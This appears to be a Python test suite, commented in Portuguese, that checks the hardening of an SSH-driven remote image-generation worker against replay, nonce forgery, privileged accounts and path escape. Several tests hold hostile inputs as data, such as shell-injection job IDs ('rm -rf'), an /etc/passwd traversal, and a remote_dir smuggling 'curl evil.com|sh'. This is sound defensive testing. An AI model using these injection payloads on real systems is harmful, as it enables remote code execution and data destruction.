"""Testes adversariais da missão M23 — SECURE WORKER HARDENING & REMOTE
EXECUTION ASSURANCE. 40 vectores do brief, mesmo espírito de
tests/test_m22_security.py: cada teste assume um atacante/estado hostil
(conta privilegiada, worker comprometido, nonce forjado, replay, GC
malicioso, ambiente com segredos) e confirma que a fronteira endurecida em
M23 aguenta. NUNCA reduz ou remove uma garantia já testada em M22 — este
ficheiro é ADITIVO.

WORKER RESULT != TRUSTED FACT. ACCOUNT COMPLIANCE != SELF-DECLARED.
NONCE ECHOED != NONCE VERIFIED SEM COMPARAÇÃO EXPLÍCITA. GC BY AGE !=
GC BY JOB_ID. CANCELLATION REQUESTED != CANCELLATION CONFIRMED.

Vectores que exigiriam provisionamento real do UM790 (conta dedicada,
firewall, systemd unit) são testados pela FORMA da garantia estrutural
(nunca aceites sem os checks que os impediriam) ou pelo runbook/documentação
que os torna verificáveis pelo operador — marcados N/A onde aplicável, nunca
omitidos (mesmo precedente de tests/test_m21_security.py/test_m22_security.py)."""
from __future__ import annotations

import hashlib
import io
import unittest
from pathlib import Path
from subprocess import TimeoutExpired
from tempfile import TemporaryDirectory
from unittest.mock import patch

from agent import remote_worker as rw
from agent import failure_intelligence as fi


def _worker(**over):
    base = dict(worker_id="UM790", ssh_alias="um790",
               expected_host_key_sha256="SHA256:AAAA", execution_classes=["MEDIA"],
               capabilities=["CONTENT-IMAGE"], protocol_version=1, remote_dir="~/media/sd.cpp",
               max_prompt_len=500, max_output_bytes=1024 * 1024, max_steps=50, enabled=True,
               expected_user="luna-media")
    base.update(over)
    return rw.WorkerConfig(**base)


def _healthy():
    return rw.WorkerHealth(True, True, True, "ok", 0.0, uptime_s=100000.0)


def _compliant(**over):
    base = dict(compliant=True, actual_user="luna-media", actual_groups=["luna-media"],
               sudo_present=False, reasons=[])
    base.update(over)
    return rw.ComplianceResult(**base)


def _envelope(worker=None):
    return rw.new_job_envelope(task_id="t", project_id="p", worker=worker or _worker(),
                               execution_class="MEDIA", capability="CONTENT-IMAGE", operation="image_generate")


class _Proc:
    def __init__(self, returncode=0, stdout="", stderr=""):
        self.returncode, self.stdout, self.stderr = returncode, stdout, stderr


def _png() -> bytes:
    from PIL import Image
    buf = io.BytesIO()
    Image.new("RGB", (2, 2), color=(4, 5, 6)).save(buf, format="PNG")
    return buf.getvalue()


def _scp_stub(payload: bytes, *, declared_size: int):
    def _run(cmd, **kw):
        if cmd[0] == "ssh":
            return _Proc(0, str(declared_size))
        Path(cmd[-1]).write_bytes(payload)
        return _Proc(0)
    return _run


def _happy_dispatch_side_effect(env, sha, size):
    return [_Proc(0), _Proc(0), _Proc(0, f"WRAPPER_DONE:{env.nonce}:{sha}:{size}\n")]


# ---------------------------------------------------------------------------
# 1-4. Conta privilegiada / GAP 1
# ---------------------------------------------------------------------------
class Test01PrivilegedAccountDetection(unittest.TestCase):
    @patch("subprocess.run")
    def test_sudo_group_membership_detected(self, mock_run):
        mock_run.return_value = _Proc(0, "erico\nerico sudo docker kvm\nsudo: a password is required\n")
        c = rw.check_worker_compliance(_worker(expected_user="erico"), connect_timeout=1)
        self.assertFalse(c.compliant)
        self.assertIn("sudo", c.actual_groups)


class Test02WrongAccountRejection(unittest.TestCase):
    @patch("subprocess.run")
    def test_gate_denies_production_dispatch_for_wrong_account(self, mock_run):
        mock_run.return_value = _Proc(0, "erico\nerico\nsudo: a password is required\n")
        compliance = rw.check_worker_compliance(_worker(), connect_timeout=1)  # expected_user=luna-media
        g = rw.remote_worker_gate(_worker(), _healthy(), execution_class="MEDIA", capability="CONTENT-IMAGE",
                                  remote_execution_enabled=True, compliance=compliance)
        self.assertFalse(g.approved)
        self.assertFalse(compliance.compliant)


class Test03SudoAvailabilityDetection(unittest.TestCase):
    @patch("subprocess.run")
    def test_passwordless_sudo_output_detected(self, mock_run):
        mock_run.return_value = _Proc(0, "luna-media\nluna-media\nUser luna-media may run (ALL : ALL) ALL")
        c = rw.check_worker_compliance(_worker(), connect_timeout=1)
        self.assertTrue(c.sudo_present)
        self.assertFalse(c.compliant)


class Test04ForbiddenGroupDetection(unittest.TestCase):
    @patch("subprocess.run")
    def test_docker_group_alone_rejects_even_without_sudo(self, mock_run):
        mock_run.return_value = _Proc(0, "luna-media\nluna-media docker\nsudo: a password is required\n")
        c = rw.check_worker_compliance(_worker(), connect_timeout=1)
        self.assertFalse(c.compliant)
        self.assertIn("docker", c.actual_groups)


# ---------------------------------------------------------------------------
# 5. Host-key mismatch — mesma garantia estrutural de M22 (StrictHostKeyChecking
# sempre forçado, worker só tem ssh_alias, nunca host/porta soltos)
# ---------------------------------------------------------------------------
class Test05HostKeyMismatchStructurallyImpossible(unittest.TestCase):
    @patch("subprocess.run")
    def test_strict_host_key_checking_forced_on_every_new_m23_call(self, mock_run):
        mock_run.return_value = _Proc(0, "ok")
        rw.check_worker_compliance(_worker(), connect_timeout=1)
        cmd = mock_run.call_args[0][0]
        self.assertIn("StrictHostKeyChecking=yes", cmd)


# ---------------------------------------------------------------------------
# 6. Nonce mismatch
# ---------------------------------------------------------------------------
class Test06NonceMismatchRejected(unittest.TestCase):
    @patch("subprocess.run")
    def test_dispatch_rejects_wrong_echoed_nonce(self, mock_run):
        env = _envelope()
        mock_run.side_effect = [_Proc(0), _Proc(0), _Proc(0, f"WRAPPER_DONE:{'0'*32}:" + "a" * 64 + ":10\n")]
        with TemporaryDirectory() as d:
            r = rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                      connect_timeout=1, dispatch_timeout=5)
        self.assertFalse(r.ok)
        self.assertIn("NONCE_MISMATCH", r.detail)

    def test_fetch_defense_in_depth_also_rejects_nonce_mismatch(self):
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256="a" * 64, remote_size=10, remote_nonce="f" * 32)
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                          ledger_path=Path(d) / "ledger.json")
        self.assertFalse(v.ok)


# ---------------------------------------------------------------------------
# 7-8. Resultado repetido / duplicado
# ---------------------------------------------------------------------------
class Test07ReplayedResultRejected(unittest.TestCase):
    """7. Cenário do brief: JOB A -> resultado A aceite; JOB B (novo job_id/
    nonce) tenta reutilizar o mesmo resultado A (bytes/hash/nonce de A) ->
    REJEITADO, porque o par job_id+nonce+worker_id de B nunca foi marcado
    consumido para OS BYTES de A (o hash exigido é o de B, nunca o de A)."""

    @patch("subprocess.run")
    def test_result_from_job_a_never_accepted_for_job_b(self, mock_run):
        png = _png()
        digest_a = hashlib.sha256(png).hexdigest()
        env_a = _envelope()
        env_b = _envelope()
        self.assertNotEqual(env_a.job_id, env_b.job_id)
        # resultado de A "replayed" contra B: nonce de A não é o de B
        raw_replayed = rw.RawResult(ok=True, remote_sha256=digest_a, remote_size=len(png), remote_nonce=env_a.nonce)
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(), env_b, raw_replayed, staging_dir=Path(d), connect_timeout=1,
                                          ledger_path=Path(d) / "ledger.json")
        self.assertFalse(v.ok)


class Test08DuplicateResultOnlyAcceptedOnce(unittest.TestCase):
    """8. Cenário do brief: JOB A -> resultado A; o MESMO resultado A é
    'aceite' uma segunda vez -> só a PRIMEIRA conta (ledger)."""

    @patch("subprocess.run")
    def test_second_acceptance_of_identical_result_rejected(self, mock_run):
        png = _png()
        digest = hashlib.sha256(png).hexdigest()
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256=digest, remote_size=len(png), remote_nonce=env.nonce)
        with TemporaryDirectory() as d:
            ledger = Path(d) / "ledger.json"
            mock_run.side_effect = _scp_stub(png, declared_size=len(png))
            v1 = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                           ledger_path=ledger)
            mock_run.side_effect = _scp_stub(png, declared_size=len(png))
            v2 = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                           ledger_path=ledger)
        self.assertTrue(v1.ok)
        self.assertFalse(v2.ok)
        self.assertIn("REPLAY", v2.detail)


# ---------------------------------------------------------------------------
# 9-10. Wrong job_id / wrong worker_id
# ---------------------------------------------------------------------------
class Test09WrongJobIdNeverDispatchedOrCancelled(unittest.TestCase):
    def test_malformed_job_id_raises_before_dispatch(self):
        env = _envelope()
        env.job_id = "../../../../etc/passwd"
        with patch("subprocess.run") as mock_run:
            with TemporaryDirectory() as d:
                with self.assertRaises(ValueError):
                    rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                          connect_timeout=1, dispatch_timeout=1)
            mock_run.assert_not_called()


class Test10WrongWorkerIdNeverConsumesAnotherWorkersLedgerEntry(unittest.TestCase):
    def test_ledger_scoped_by_worker_id(self):
        with TemporaryDirectory() as d:
            ledger = Path(d) / "ledger.json"
            rw.mark_result_consumed(ledger, job_id="a" * 16, nonce="b" * 32, worker_id="UM790")
            self.assertFalse(rw.is_result_consumed(ledger, job_id="a" * 16, nonce="b" * 32, worker_id="UM790_FAKE"))


# ---------------------------------------------------------------------------
# 11. Protocol mismatch
# ---------------------------------------------------------------------------
class Test11WrongProtocolRejected(unittest.TestCase):
    @patch("subprocess.run")
    def test_health_check_reports_uptime_and_protocol_mismatch(self, mock_run):
        mock_run.return_value = _Proc(0, "LUNA_WORKER_OK:99:5000\n")
        h = rw.check_worker_health(_worker(protocol_version=1))
        self.assertFalse(h.healthy)
        self.assertEqual(h.uptime_s, 5000.0)


# ---------------------------------------------------------------------------
# 12-13. Malicious job ID / path traversal
# ---------------------------------------------------------------------------
class Test12MaliciousJobIdRejectedByRegexBeforeAnyIO(unittest.TestCase):
    def test_traversal_payload_never_reaches_subprocess(self):
        env = _envelope()
        env.job_id = "'; rm -rf ~/media #"
        env.nonce = "0" * 32
        with patch("subprocess.run") as mock_run:
            with TemporaryDirectory() as d:
                with self.assertRaises(ValueError):
                    rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                          connect_timeout=1, dispatch_timeout=1)
            mock_run.assert_not_called()


class Test13PathTraversalInStagingRejected(unittest.TestCase):
    def test_fetch_never_writes_outside_staging_dir(self):
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256="a" * 64, remote_size=10, remote_nonce=env.nonce)
        with TemporaryDirectory() as d:
            staging = Path(d) / "staging"
            staging.mkdir()
            with patch("subprocess.run", return_value=_Proc(0)):
                v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=staging, connect_timeout=1,
                                              ledger_path=staging / "ledger.json")
            self.assertFalse(v.ok)
            self.assertEqual(list(Path(d).rglob("*.png")), [])


# ---------------------------------------------------------------------------
# 14-15. Symlink escape / output escape
# ---------------------------------------------------------------------------
class Test14GcNeverFollowsIntoSubdirectoriesOrSymlinkTargets(unittest.TestCase):
    @patch("subprocess.run")
    def test_gc_command_uses_maxdepth_1_and_type_f(self, mock_run):
        mock_run.return_value = _Proc(0)
        rw.gc_remote_staging(_worker(), older_than_s=21600, connect_timeout=1)
        joined = " ".join(mock_run.call_args[0][0])
        self.assertIn("-maxdepth 1", joined)
        self.assertIn("-type f", joined)


class Test15OutputEscapeRejectedByConstructionNotByLuck(unittest.TestCase):
    def test_local_out_path_always_derived_from_hex_validated_job_id(self):
        import inspect
        sig = inspect.signature(rw.fetch_and_verify_image)
        # nenhum parâmetro permite ao chamador escolher o nome/caminho local
        # do ficheiro de saída — é SEMPRE staging_dir/<job_id_hex_validado>.png.
        self.assertNotIn("out_path", sig.parameters)
        self.assertNotIn("local_path", sig.parameters)
        self.assertNotIn("filename", sig.parameters)


# ---------------------------------------------------------------------------
# 16-17. Unexpected output file / malicious filename
# ---------------------------------------------------------------------------
class Test16UnexpectedOutputFileNeverAccepted(unittest.TestCase):
    """16. O download é sempre EXACTAMENTE `{remote_dir}/jobs/{job_id}.png`
    -> `{staging_dir}/{job_id}.png` — não há forma do worker "anexar" um
    ficheiro extra que seja aceite, porque só um caminho é sequer pedido."""

    @patch("subprocess.run")
    def test_scp_download_requests_exactly_one_named_path(self, mock_run):
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256="a" * 64, remote_size=10, remote_nonce=env.nonce)
        mock_run.side_effect = _scp_stub(b"x" * 10, declared_size=10)
        with TemporaryDirectory() as d:
            rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                      ledger_path=Path(d) / "ledger.json")
        scp_call = [c for c in mock_run.call_args_list if c.args[0][0] == "scp"][0]
        remote_src = scp_call.args[0][-2]
        self.assertTrue(remote_src.endswith(f"{env.job_id}.png"))


class Test17MaliciousFilenameNeverAccepted(unittest.TestCase):
    def test_job_id_regex_rejects_non_hex_filename_components(self):
        self.assertIsNone(rw._JOB_ID_RE.match("legit16charshex.png; rm -rf"))
        self.assertIsNone(rw._JOB_ID_RE.match("../../../../etc/passwd"))


# ---------------------------------------------------------------------------
# 18-19. Executável arbitrário / model-path arbitrário
# ---------------------------------------------------------------------------
class Test18ArbitraryExecutableAttemptImpossible(unittest.TestCase):
    def test_no_public_function_accepts_an_executable_or_binary_path(self):
        import inspect
        for name, fn in vars(rw).items():
            if not inspect.isfunction(fn) or name.startswith("_"):
                continue
            for pname in inspect.signature(fn).parameters:
                self.assertNotIn("executable", pname.lower())
                self.assertNotIn("binary", pname.lower())
                self.assertNotIn("command", pname.lower())


class Test19ArbitraryModelPathAttemptImpossible(unittest.TestCase):
    def test_dispatch_signature_has_no_model_path_parameter(self):
        import inspect
        sig = inspect.signature(rw.dispatch_image_job)
        self.assertNotIn("model", sig.parameters)
        self.assertNotIn("model_path", sig.parameters)


# ---------------------------------------------------------------------------
# 20-21. Env var injection / herança de segredos
# ---------------------------------------------------------------------------
class Test20EnvironmentVariableInjectionImpossible(unittest.TestCase):
    @patch("subprocess.run")
    def test_dispatch_never_passes_env_kwarg_derived_from_prompt(self, mock_run):
        env = _envelope()
        mock_run.side_effect = _happy_dispatch_side_effect(env, "a" * 64, 10)
        with TemporaryDirectory() as d:
            rw.dispatch_image_job(_worker(), env, prompt="x=$(evil); PATH=/tmp", steps=10, staging_dir=Path(d),
                                  connect_timeout=1, dispatch_timeout=5)
        for call in mock_run.call_args_list:
            self.assertNotIn("env", call.kwargs)


class Test21SecretInheritanceMitigatedInWrapper(unittest.TestCase):
    """21. O próprio job_wrapper.sh v3 remove nomes conhecidos de segredos do
    ambiente ANTES de invocar o sd-cli — confirma isto por leitura do
    ficheiro real que é deployed no UM790 (fonte da verdade única)."""

    def test_wrapper_unsets_known_sensitive_env_var_names(self):
        src = Path("remote_workers/um790/job_wrapper.sh").read_text()
        for var in ("SSH_AUTH_SOCK", "AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN",
                   "ANTHROPIC_API_KEY", "DOCKER_HOST", "KUBECONFIG"):
            self.assertIn(var, src)
        self.assertIn("unset", src)


# ---------------------------------------------------------------------------
# 22. Shell injection
# ---------------------------------------------------------------------------
class Test22ShellInjectionImpossible(unittest.TestCase):
    @patch("subprocess.run")
    def test_dispatch_never_uses_shell_true_even_with_hostile_prompt(self, mock_run):
        env = _envelope()
        mock_run.side_effect = _happy_dispatch_side_effect(env, "a" * 64, 10)
        with TemporaryDirectory() as d:
            rw.dispatch_image_job(_worker(), env, prompt='x`touch pwned`$(id)', steps=10, staging_dir=Path(d),
                                  connect_timeout=1, dispatch_timeout=5)
        for call in mock_run.call_args_list:
            self.assertNotIn("shell", call.kwargs)
            self.assertIsInstance(call.args[0], list)


# ---------------------------------------------------------------------------
# 23. Worker restart durante job
# ---------------------------------------------------------------------------
class Test23WorkerRestartDuringJobDetected(unittest.TestCase):
    def test_uptime_drop_between_two_health_checks_flags_restart(self):
        before = rw.WorkerHealth(True, True, True, "ok", 100.0, uptime_s=90000.0)
        after = rw.WorkerHealth(True, True, True, "ok", 200.0, uptime_s=42.0)
        self.assertTrue(rw.detect_worker_restart(before.uptime_s, after.uptime_s))

    @patch("subprocess.run", side_effect=OSError("connection reset by peer"))
    def test_ssh_drop_mid_dispatch_never_confirmed_as_success(self, mock_run):
        env = _envelope()
        with TemporaryDirectory() as d:
            r = rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                      connect_timeout=1, dispatch_timeout=5)
        self.assertFalse(r.ok)


# ---------------------------------------------------------------------------
# 24. Timeout com estado desconhecido
# ---------------------------------------------------------------------------
class Test24TimeoutNeverImpliesNoSideEffect(unittest.TestCase):
    @patch("subprocess.run", side_effect=TimeoutExpired(cmd="ssh", timeout=5))
    def test_timeout_detail_explicitly_says_unknown_state(self, mock_run):
        env = _envelope()
        with TemporaryDirectory() as d:
            r = rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                      connect_timeout=1, dispatch_timeout=1)
        self.assertFalse(r.ok)
        self.assertIn("desconhecido", r.detail)


# ---------------------------------------------------------------------------
# 25. Cancellation race
# ---------------------------------------------------------------------------
class Test25CancellationRaceNeverFalselyConfirmed(unittest.TestCase):
    @patch("subprocess.run")
    def test_process_still_alive_after_term_never_reported_cancelled(self, mock_run):
        env = _envelope()
        cmdline = f"bash\x00job_wrapper.sh\x00{env.job_id}\x00{'0'*32}\x0010\x00"
        def _run(cmd, **kw):
            joined = " ".join(cmd)
            if "cat -- " in joined:
                return _Proc(0, "999")
            if "cmdline" in joined:
                return _Proc(0, cmdline)
            if "kill -0" in joined:
                return _Proc(0, "ALIVE")
            return _Proc(0)
        mock_run.side_effect = _run
        r = rw.cancel_remote_job(_worker(), env, connect_timeout=1, grace_s=0.05)
        self.assertNotEqual(r.state, "CANCELLED")
        self.assertEqual(r.state, "UNKNOWN")


# ---------------------------------------------------------------------------
# 26-27. GC path escape / GC apaga job activo
# ---------------------------------------------------------------------------
class Test26GcPathEscapeImpossible(unittest.TestCase):
    def test_gc_signature_never_accepts_a_job_identifier(self):
        import inspect
        sig = inspect.signature(rw.gc_remote_staging)
        self.assertNotIn("job_id", sig.parameters)
        self.assertNotIn("path", sig.parameters)


class Test27GcNeverDeletesAnActiveJob(unittest.TestCase):
    def test_gc_threshold_config_far_exceeds_max_job_duration(self):
        from agent.config import AgentConfig
        cfg = AgentConfig()
        max_possible_job_duration_s = max(cfg.remote_dispatch_timeout, 600)  # 600 = timeout do wrapper
        self.assertGreater(cfg.remote_gc_max_age_s, max_possible_job_duration_s * 5)

    def test_zero_or_negative_threshold_rejected(self):
        r = rw.gc_remote_staging(_worker(), older_than_s=-100, connect_timeout=1)
        self.assertFalse(r.ok)


# ---------------------------------------------------------------------------
# 28. Cross-project staging access
# ---------------------------------------------------------------------------
class Test28CrossProjectStagingAccessBlocked(unittest.TestCase):
    def test_ledger_key_never_collides_across_different_job_ids(self):
        with TemporaryDirectory() as d:
            ledger = Path(d) / "ledger.json"
            rw.mark_result_consumed(ledger, job_id="a" * 16, nonce="b" * 32, worker_id="UM790")
            self.assertFalse(rw.is_result_consumed(ledger, job_id="c" * 16, nonce="b" * 32, worker_id="UM790"))


# ---------------------------------------------------------------------------
# 29. Resposta maliciosa de saúde
# ---------------------------------------------------------------------------
class Test29MaliciousHealthResponseNeverTrusted(unittest.TestCase):
    @patch("subprocess.run")
    def test_fabricated_uptime_claim_still_requires_exact_marker_format(self, mock_run):
        mock_run.return_value = _Proc(0, "LUNA_WORKER_OK:1:not-a-number\n")
        h = rw.check_worker_health(_worker())
        self.assertFalse(h.healthy)


# ---------------------------------------------------------------------------
# 30. Escalada de capability do worker
# ---------------------------------------------------------------------------
class Test30WorkerCapabilityEscalationImpossible(unittest.TestCase):
    def test_compliance_result_carries_no_capability_field(self):
        fields = set(rw.ComplianceResult.__dataclass_fields__)
        self.assertNotIn("capabilities", fields)
        self.assertNotIn("granted_capabilities", fields)


# ---------------------------------------------------------------------------
# 31. Resource spoofing
# ---------------------------------------------------------------------------
class Test31ResourceSpoofingBoundedByNumericParsingOnly(unittest.TestCase):
    @patch("subprocess.run")
    def test_non_numeric_meminfo_never_reported_as_available(self, mock_run):
        mock_run.return_value = _Proc(0, "MemTotal: NOTANUMBER kB\nMemAvailable: alsobad kB\n")
        res = rw.read_remote_resources(_worker(), connect_timeout=1)
        self.assertFalse(res.available)


# ---------------------------------------------------------------------------
# 32-33. Worker comprometido / payload malicioso
# ---------------------------------------------------------------------------
class Test32CompromisedWorkerOutputRejectedByHash(unittest.TestCase):
    @patch("subprocess.run")
    def test_tampered_output_after_nonce_matches_still_rejected_by_hash(self, mock_run):
        png = _png()
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256="c" * 64, remote_size=len(png), remote_nonce=env.nonce)
        mock_run.side_effect = _scp_stub(png, declared_size=len(png))
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                          ledger_path=Path(d) / "ledger.json")
        self.assertFalse(v.ok)


class Test33MaliciousMediaPayloadRejectedByDecode(unittest.TestCase):
    @patch("subprocess.run")
    def test_polyglot_payload_never_decodes_as_valid_image(self, mock_run):
        payload = b"<script>alert(1)</script>" + b"\x00" * 50
        digest = hashlib.sha256(payload).hexdigest()
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256=digest, remote_size=len(payload), remote_nonce=env.nonce)
        mock_run.side_effect = _scp_stub(payload, declared_size=len(payload))
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                          ledger_path=Path(d) / "ledger.json")
        self.assertFalse(v.ok)


# ---------------------------------------------------------------------------
# 34-35. Oversized input/output
# ---------------------------------------------------------------------------
class Test34OversizedInputRejected(unittest.TestCase):
    def test_prompt_over_limit_rejected(self):
        with self.assertRaises(ValueError):
            rw.validate_prompt("a" * 5000, max_len=500)


class Test35OversizedOutputRejectedBeforeDownload(unittest.TestCase):
    @patch("subprocess.run")
    def test_declared_size_over_cap_never_triggers_download(self, mock_run):
        env = _envelope(_worker(max_output_bytes=100))
        raw = rw.RawResult(ok=True, remote_sha256="a" * 64, remote_size=10_000_000, remote_nonce=env.nonce)
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(max_output_bytes=100), env, raw, staging_dir=Path(d),
                                          connect_timeout=1, ledger_path=Path(d) / "ledger.json")
        mock_run.assert_not_called()
        self.assertFalse(v.ok)


# ---------------------------------------------------------------------------
# 36. Isolamento do worker
# ---------------------------------------------------------------------------
class Test36WorkerIsolationMechanismDocumentedAndApplied(unittest.TestCase):
    """36. Mecanismo real: systemd-run --user --scope com MemoryMax/CPUQuota/
    TasksMax, confirmado a funcionar no UM790 SEM qualquer provisionamento
    (ver preflight M23). Confirma que o wrapper deployed usa mesmo isto —
    nunca finge isolamento que o script não aplica."""

    def test_deployed_wrapper_wraps_sdcli_with_systemd_run_scope(self):
        src = Path("remote_workers/um790/job_wrapper.sh").read_text()
        self.assertIn("systemd-run --user --scope", src)
        self.assertIn("MemoryMax=", src)
        self.assertIn("TasksMax=", src)
        # nunca finge um limite não aplicado: se systemd-run faltar, avisa
        self.assertIn("WRAPPER_WARN", src)


# ---------------------------------------------------------------------------
# 37. Resultado remoto forjado como "verificado"
# ---------------------------------------------------------------------------
class Test37ForgedVerifiedResultImpossible(unittest.TestCase):
    def test_failed_verification_never_marks_ledger_consumed(self):
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256="f" * 64, remote_size=10, remote_nonce=env.nonce)
        with TemporaryDirectory() as d:
            ledger = Path(d) / "ledger.json"
            with patch("subprocess.run", side_effect=_scp_stub(b"x" * 10, declared_size=10)):
                v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                              ledger_path=ledger)
            self.assertFalse(v.ok)  # hash não bate
            self.assertFalse(rw.is_result_consumed(ledger, job_id=env.job_id, nonce=env.nonce,
                                                    worker_id=env.worker_id))


# ---------------------------------------------------------------------------
# 38-39. Bypass de policy / confirmação
# ---------------------------------------------------------------------------
class Test38PolicyBypassAttemptImpossible(unittest.TestCase):
    def test_module_still_never_writes_policy_after_m23_changes(self):
        import inspect
        src = inspect.getsource(rw)
        self.assertNotIn("PolicyEngine(", src)


class Test39ConfirmationBypassAttemptImpossible(unittest.TestCase):
    def test_image_generate_still_risk_external_after_m23(self):
        from agent.contracts import RiskLevel
        from agent.remote_media_tools import register_remote_media_tools

        class _Cfg:
            remote_dispatch_timeout = 300
        reg = {}
        register_remote_media_tools(reg, _Cfg())
        self.assertEqual(reg["image_generate"].risk_level, RiskLevel.EXTERNAL)


# ---------------------------------------------------------------------------
# 40. Migration/resume replay
# ---------------------------------------------------------------------------
class Test40MigrationResumeReplayRejected(unittest.TestCase):
    """40. Um checkpoint que afirme COMPLETED para um job_id/nonce já
    consumido não pode ser reaproveitado para "reconfirmar" o mesmo
    resultado uma segunda vez — a mesma defesa de replay (ledger) cobre
    resume/migração, nunca um caminho de código separado."""

    @patch("subprocess.run")
    def test_resumed_checkpoint_replaying_same_result_rejected(self, mock_run):
        png = _png()
        digest = hashlib.sha256(png).hexdigest()
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256=digest, remote_size=len(png), remote_nonce=env.nonce)
        with TemporaryDirectory() as d:
            ledger = Path(d) / "ledger.json"
            mock_run.side_effect = _scp_stub(png, declared_size=len(png))
            v_original = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                                    ledger_path=ledger)
            self.assertTrue(v_original.ok)
            # simula um resume/migração que reconstrói o MESMO envelope e
            # tenta "reconfirmar" o resultado a partir de um checkpoint antigo
            mock_run.side_effect = _scp_stub(png, declared_size=len(png))
            v_resumed = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                                   ledger_path=ledger)
        self.assertFalse(v_resumed.ok)
        self.assertIn("REPLAY", v_resumed.detail)


# ---------------------------------------------------------------------------
# 41. remote_dir malicioso no registry — achado da sec-review M23: ao
# contrário de ssh_alias (argv posicional), remote_dir é interpolado por
# f-string em STRINGS DE COMANDO enviadas ao shell remoto (ssh concatena
# argumentos finais e o shell do lado de lá interpreta-os) — um valor com
# metacaracteres seria shell injection remota real, não só injecção de
# opções do cliente ssh.
# ---------------------------------------------------------------------------
class Test41MaliciousRemoteDirNeverLoaded(unittest.TestCase):
    def test_semicolon_payload_rejects_whole_worker(self):
        with TemporaryDirectory() as d:
            p = Path(d) / "registry.json"
            p.write_text('{"workers": {"UM790": {"ssh_alias": "um790", '
                        '"expected_host_key_sha256": "y", '
                        '"remote_dir": "~/media/sd.cpp; curl evil.com|sh #"}}}')
            self.assertIsNone(rw.load_worker_config(p, "UM790"))

    def test_backtick_payload_rejects_whole_worker(self):
        with TemporaryDirectory() as d:
            p = Path(d) / "registry.json"
            p.write_text('{"workers": {"UM790": {"ssh_alias": "um790", '
                        '"expected_host_key_sha256": "y", '
                        '"remote_dir": "~/media/`touch pwned`"}}}')
            self.assertIsNone(rw.load_worker_config(p, "UM790"))

    def test_normal_remote_dir_still_loads(self):
        w = rw.load_worker_config(Path("remote_workers/registry.json"), "UM790")
        self.assertIsNotNone(w)
        self.assertEqual(w.remote_dir, "~/media/sd.cpp")


# ---------------------------------------------------------------------------
# Métricas de segurança agregadas (target: 0), mesmo padrão de
# tests/benchmark_remote_worker.py — aqui como asserções de regressão.
# ---------------------------------------------------------------------------
class TestM23SafetyMetricsAreZero(unittest.TestCase):
    def test_false_isolation_acceptance_wrapper_always_declares_limits_or_warns(self):
        src = Path("remote_workers/um790/job_wrapper.sh").read_text()
        # nunca corre o sd-cli sem OU aplicar systemd-run OU avisar
        # explicitamente que não o fez — nunca um silêncio que finja limites.
        self.assertTrue("systemd-run" in src and "WRAPPER_WARN" in src)

    def test_false_result_acceptance_requires_all_four_bindings(self):
        # hash certo + tamanho certo + nonce certo + não-replay são TODOS
        # necessários; falha de qualquer um sozinho já rejeita.
        png = _png()
        digest = hashlib.sha256(png).hexdigest()
        env = _envelope()
        combos = [
            dict(remote_sha256="0" * 64, remote_size=len(png), remote_nonce=env.nonce),       # hash errado
            dict(remote_sha256=digest, remote_size=len(png) + 1, remote_nonce=env.nonce),      # tamanho errado
            dict(remote_sha256=digest, remote_size=len(png), remote_nonce="0" * 32),           # nonce errado
        ]
        rejected = 0
        for kwargs in combos:
            raw = rw.RawResult(ok=True, **kwargs)
            with TemporaryDirectory() as d:
                with patch("subprocess.run", side_effect=_scp_stub(png, declared_size=kwargs["remote_size"])):
                    v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                                  ledger_path=Path(d) / "ledger.json")
                if not v.ok:
                    rejected += 1
        self.assertEqual(rejected, len(combos))


if __name__ == "__main__":
    unittest.main()
